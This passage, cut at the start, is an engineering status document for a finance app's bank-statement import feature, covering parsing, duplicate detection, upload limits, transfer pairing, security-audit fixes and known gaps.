`OfxXmlFactory` only, QIF, and RFC 4180 CSV — then one interpreter. Amounts go through
`ImportAmountLexer`; dates through `ImportDateParser` (`STRICT`, `uuuu`). Every refusal is an
`ImportRefusal` carrying a fixed code and reason, never a parser's message.

**Duplicates and the digest.** `RowIdentity` (account id inside every hash; the bank's identifier
when it is unique in the file, else a fingerprint with an occurrence ordinal), `ImportClassifier`
(tier 1 exact, tier 2 suspected, one-to-one, closest date first), and `PreviewDigest` over the
account, its currency and every row's classification and content.

**The writer.** One transaction: re-read the account, refuse an archived one, re-classify, compare
the digest, accept overrides only for suspected rows, bulk-insert payees with `INSERT … ON
CONFLICT DO NOTHING` then select, write the rows `CLEARED` with no category, and turn a lost race on
either unique index into `409 import-preview-stale` with nothing written.

**Transfers (rule 12).** Each leg keeps its own date and note (`fromDate`/`toDate`,
`fromNote`/`toNote`), `PATCH` writes only what it is sent, and pair and split are built as
[transfers.md](transfers.md) now describes.

**Edge.** `ImportBodyLimitFilter` runs before Spring Security on the two upload routes: a
`Content-Encoding` other than `identity` is `415`; a declared length over the cap is `413`; and an
undeclared (chunked) body is counted as it streams, so Jackson is stopped one byte past the cap.
`frontend/nginx.conf` has `location /api/imports` with `client_max_body_size 7m` (5 MiB of file
as base64 plus the JSON around it), request and response buffering to disk off, and nginx's own
`413` rewritten to the API's problem shape. `tools/nginx-check.sh` (run by `tools/verify.sh` when
Docker is available) sends bodies just under and over the cap, with and without `Content-Length`,
through the real config.

**UI.** `/import` (page, mapping component, preview component), reached from the ledger's
**Import a statement** and each open account's **Import**. The ledger gains **This is a transfer…**
and **Split into two rows**, and accepts `?accountId=` so the success state can open it filtered.
**User guide:** `userguide/features/import-a-bank-statement.md` and
`userguide/features/pair-two-rows-into-a-transfer.md`, captured from the running UI.

### Where the spec was silent, and the stricter option was taken

- **Multipart is off for the whole API** (`spring.servlet.multipart.enabled: false`). Spring
  parses multipart eagerly and Tomcat writes every part to disk before any controller can refuse
  it; no route here takes multipart. A multipart upload is `415` and no `MultipartResolver` exists.
- **Body limits run before authentication.** An anonymous oversized or compressed body is refused
  without being read, and an anonymous chunked body is refused by Spring Security without being
  read. The counting stream holds no buffer of its own.
- **The limits the spec left open:** 12,000 lines for CSV and 200,000 for QIF in the pre-scan,
  4,096 characters per line, 64 CSV columns, OFX depth 32, 200,000 elements, element names of 64
  characters and leaves of 1,024, and a 15 s parse deadline checked every 256 records on a
  monotonic clock.
- **The concurrency gate answers `429` with `Retry-After: 15`**, and a refused caller never holds a
  slot. The rate limit (30 per user per 10 minutes) counts previews and commits together and is
  checked after the role, so a `VIEWER` cannot spend anybody's budget.
- **UTF-7 and a UTF-32 BOM are refused** whatever the file declares; a byte a single-byte charset
  does not define is an error, never a replacement character; and the charset allowlist is a name
  comparison, never a `Charset.forName` lookup of a client string.
- **OFX 2.x:** an `ENTITY_REFERENCE` event is a refusal (`not-a-statement`) even though nothing is
  declared to resolve, and the factory's resolver throws if anything ever asks it to fetch.
  **OFX 1.x:** a bare `&` is literal text and an unknown `&name;` marks the row
  `row-entity-unknown` rather than being looked up.
- **An archived account is refused at preview too**, not only at commit.
- **An option that does not apply to the format is a `400` naming it** (a delimiter with an OFX
  file), rather than being ignored.
- **The preview response is asserted `Cache-Control: no-store`** (`ImportIT.a_preview_is_never_cached`).
  The header comes from the API-wide security headers; the test makes sure it stays true for the one
  response that carries a statement's rows.
- **Pairing offers only rows that went the other way.** The sheet leaves out this row, rows in the
  same account, existing legs and rows with the same sign — the pair rules, not a guess. Nothing is
  ranked and amounts are not compared.

### Deviations from this doc

- **Entry points.** The admin Connections card and the Bills & Income **Import CSV** button
  (decision 2 and 2b) are not built: neither screen exists in the app yet, so there was nothing to
  add them to. The ledger and every account row link to `/import`.
- **The CSV mapping** uses one list of "Column 1 · Posted → [Date]" selects in both viewports,
  above a table of the first records that scrolls inside its own box, instead of a select above
  each column on desktop and a list on a phone. Two controls with one meaning would be two things
  for a screen reader to get wrong.
- **A Recent imports list** on the import page, with **Undo** on each batch that still has rows to
  remove. The UI section offers undo only on the success state, which is lost on navigation.
- **The preview response adds `suggestedCharset`** (`windows-1252` when the charset is still a
  question), shown preselected in the charset select and applied only on **Update preview**.
- **UI fixtures for import are hand-written**, not generated from the server as the debt fixtures
  are. Their arithmetic (balance now, after, with suspected rows) is written out in minor units in
  `tools/ui/fixtures/demo-data.ts`.
- **The browser harness ran on port 4312.** Port 4200 was held throughout by the main checkout's
  own dev server (running for over nine hours), which was not stopped; `tools/ui-check.sh --url
  http://localhost:4312` and `tools/userguide-capture.sh --url http://localhost:4312` ran against
  this branch's own dev server instead.

### After the slice-12 security audit

The audit found the parsers sound (XXE, entities, quote bombs, amount and date lexers, charsets,
no disk, no logged content, digest, scoping, V19). It found one high and two medium problems,
all fixed before the slice was pushed:

- **High: the suspected-duplicate match was quadratic.** It listed every (row, candidate) pair
  within ±3 days and sorted them, so a member who committed 10,000 rows of one amount on one date
  and then previewed a second such file built 100 million pairs, and the instance ran out of
  memory. `ImportClassifier` now makes the same greedy choice in O(rows + candidates): one pass
  per distance (0–3 days), with candidates indexed by (amount, date) and a pointer per index.
  `ImportClassifierTest` runs the 10,000 × 10,000 case in well under a second. It also checks,
  over 300 random inputs, that the choice matches the old pairwise one exactly, because the
  preview digest is built from it. Reversing the tie-break fails that check.
- **Medium: a body was parsed before admission.** Jackson read the whole base64 field before the
  role check, the rate limiter and the concurrency gate, and a `VIEWER` was never rate-limited.
  `ImportAdmissionInterceptor` now runs in `preHandle`, before argument resolution reads the body.
  It checks the role, counts the rate limit and takes **this user's** slot: one upload in flight
  per user. It releases the slot in `afterCompletion`. **The instance's two parse slots are taken
  only after the body is read**, in `ImportService`. The first version of this fix took them in
  the interceptor, and the security re-audit found that two writers dripping slow uploads could
  then hold both and stop every household importing. `ImportLimitsIT` proves the order with
  bodies that are not JSON, over both transports. A viewer gets `403` and a busy user gets `429`,
  with neither body read. With both instance slots held, a caller is still admitted and read
  (`400`) and only the parse gets `429`. A request the handler refuses gives its slot back.
  "A refused caller costs no parsing" (rule 3) is now true for JSON as well. An interceptor that
  finds no `TransportAuthentication` refuses with `401` rather than waving the request through.
- **Medium: pairing could turn an envelope entry into a transfer leg.** That undid the envelope
  rule that a transfer is not spending. Pairing now refuses either row if it is logged against an
  envelope (`409 transfer-leg-in-envelope`), and the person takes the row out of the envelope
  first. This replaces rule 12's "links … are not touched" for envelopes. Bills, debts and goals
  only reference a transaction as evidence, and stay as the rule says.
  The check cannot be raced. Filing a row in an envelope inserts an entry and never touches the
  row, so the version check could not see it. Pairing and filing now both lock the row
  (`TransactionRepository.findByIdAndHouseholdIdForUpdate`), and pairing takes its two locks in
  id order, so whichever commits second sees the first. There is no database trigger behind
  this. A deferred constraint tying `envelope_entries` to non-transfer rows would be the
  backstop, and would need its own migration.

The import and pairing routes also joined `AuthorizationIT`'s central 401 sweep, taken from
`ImportAuthorizationIT.everyRoute()`. The static analysis the interrupted gate never reached is
clean: four SpotBugs findings and two PMD violations were fixed, and one SpotBugs exclusion for
`ImportPayees`' injected `JdbcTemplate` is argued in `spotbugs-exclude.xml`.

### Known gaps

- **From the slice-12 audit, left open (low):**
  - **A saved CSV mapping can hold cell values.** Its labels and header hash come from whichever
    row the person chose as the header row (1–20). If that row is a data row, its date, payee and
    amount are stored, cut to 32 characters, along with a hash of the row. That bends ADR-0038's
    "never a cell value, never a hash of the file". The fix is to store labels only for a row
    confirmed as a header, or role → index only.
  - **Charset candidates return whole lines**, cut to 64 characters, rather than cells. In OFX 1.x
    a line can hold `<ACCTID>`. They only ever go back to the person who uploaded the file. The fix
    is to sample text from allowed fields only.
  - **nginx allows 7 MiB and the API's body cap is about 7.03 MiB.** A file at the 5 MiB cap with a
    very large override list gets nginx's `413`, which is well-formed but comes from the wrong
    layer.
- **The UI fixtures for import are hand-written**, unlike the debt, goal and report fixtures,
  which are generated from the real server. The preview arithmetic in the screenshots and the
  user guide was checked by hand, not produced by the application. Generating it through
  `DemoFixtureIT`, by posting a real OFX file, would bring import in line.
- **`AmountText.parse` still accepts exponent notation** (see Implementation notes and
  `gotchas.md`). Import does not use it.
- **The ledger's own "Needs a category" and money-in colours use fixed `-700` ramp steps** that
  fail contrast on the dark ground; the import preview uses the text roles instead.
- **Nothing proves `proxy_max_temp_file_size 0` by test.** A preview response is far below the
  size at which nginx would spool it, so the response-side setting is configured, not exercised.

## Implementation notes

Found while writing this doc. Each needs action outside this file, and none was changed here.

- **`AmountText.parse` is not a safe backstop for unvalidated text.** Its Javadoc calls it "the
  backstop for anything that arrives without having passed one [`@Pattern`]". But it calls
  `new BigDecimal(text)`, which accepts exponent notation, and `1E+10000000` passes its scale check
  and costs about 4.4 s in `Money.of`'s `setScale` (measured 2026-11-25). Every JSON caller today is
  protected by a DTO `@Pattern`. Import must not rely on it (rule 7), and the backstop itself should
  refuse exponent notation and non-ASCII digits. This belongs in `gotchas.md`.
- **`frontend/nginx.conf` sets no `client_max_body_size`**, so every `/api` body over 1 MiB already
  gets an nginx `413`. That is harmless today and will break import on its first real statement.
  *Resolved in slice 12:* `location /api/imports` carries its own 7 MiB cap; every other route
  keeps the 1 MiB default, and `tools/nginx-check.sh` proves both.
- **`api-style.md` says money-moving endpoints accept an `Idempotency-Key` header. Nothing in the
  backend implements one** (`POST /api/transactions` and `POST /api/transfers` included). Import
  gets idempotency from its digest instead (rule 1). The style guide and the code disagree, and that
  is worth resolving one way or the other.
- **`PayeeService.getOrCreate` retries a lost unique-index race by catching
  `DataIntegrityViolationException` and querying again in the same transaction.** In PostgreSQL a
  failed statement aborts the surrounding transaction unless a savepoint was taken, so the retry may
  itself fail. Not verified here. A test that races two creates of one payee inside one transaction
  would settle it. Import creates payees in bulk inside one transaction, so it should use
  `INSERT … ON CONFLICT DO NOTHING` and then select, not rely on that retry.
